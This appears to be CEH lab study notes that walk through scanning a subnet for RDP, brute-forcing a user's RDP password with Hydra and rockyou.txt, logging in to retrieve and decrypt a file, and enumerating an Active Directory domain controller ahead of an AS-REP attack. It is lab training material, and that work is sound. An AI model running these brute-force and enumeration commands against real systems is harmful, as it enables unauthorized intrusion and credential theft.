## dentify Machine with RDP Enabled
🔹 What is RDP?

RDP = Remote Desktop Protocol

Runs on TCP port 3389

✅ STEP 1: Scan the subnet for RDP
nmap -p 3389 10.10.55.0/24

🔎 Output you are looking for:
10.10.55.23
3389/tcp open  ms-wbt-server


📌 This IP is the RDP-enabled machine

Example:

10.10.55.23


(Your IP may differ)

🧩 TASK 2: Crack RDP Credentials for User “Jones”

CEH labs usually provide users.txt & rockyou.txt.

✅ STEP 2: Use Hydra to crack RDP
hydra -l jones -P rockyou.txt rdp://10.10.55.23

🔎 Successful Output Example:
[3389][rdp] host: 10.10.55.23  login: jones  password: winter2023


📌 Password found for user Jones

🧩 TASK 3: Login via RDP and Obtain hide.cfe
✅ STEP 3: Connect to RDP
xfreerdp /u:jones /p:winter2023 /v:10.10.55.23


(Replace password with the one you cracked)

✅ STEP 4: Locate the File

On Windows target:

Navigate folders

Find:

hide.cfe


Copy it to your Linux attacker machine
(use SMB / shared folder / drag-drop if enabled)

🧩 TASK 4: Decrypt hide.cfe Using Jones’s Password

The question says:

Use Jones’s password to extract the image

So hide.cfe is password-protected encrypted file.

✅ STEP 5: Decrypt the File

Most CEH labs use OpenSSL or 7zip.

Try 7zip first:
7z x hide.cfe

When prompted:
Enter password:
➡️ Enter Jones’s password (e.g., winter2023)
✅ Result:

You will get an image file, for example:

secret.png
or
hidden.jpg

🧩 TASK 5: Calculate CRC32 of the Image
✅ STEP 6: Calculate CRC32
crc32 secret.png
OR
cksum secret.png

🔎 Output Example:
2458392741
# # Domain controler Enumeration
nmap --script smb-os-discovery <DC-IP>

**Method 2:** 
Enum4linux (CEH FAVORITE) __> enum4linux -a <DC-IP>

**LDAP Enumeration (If Allowed)**
ldapsearch -x -H ldap://<DC-IP> -s base namingcontexts
output: DC=SKILL,DC=CEH
✔ Domain structure identified

**STEP 6: Enumerate Domain Users (For AS-REP)**
If anonymous SMB is allowed:
enum4linux -U <DC-IP>
OR
rpcclient -U "" <DC-IP>
enumdomusers
📌 Save users to users.txt
________________________________________
✅ STEP 7: Verify Kerberos (Before AS-REP)
nmap -p 88 <DC-IP>
If open → AS-REP possible
________________________________________
🧠 CEH PRACTICAL MEMORY FLOW
Live hosts
 → AD ports
 → Domain Controller
 → Domain name
 → Users
 → AS-REP attack
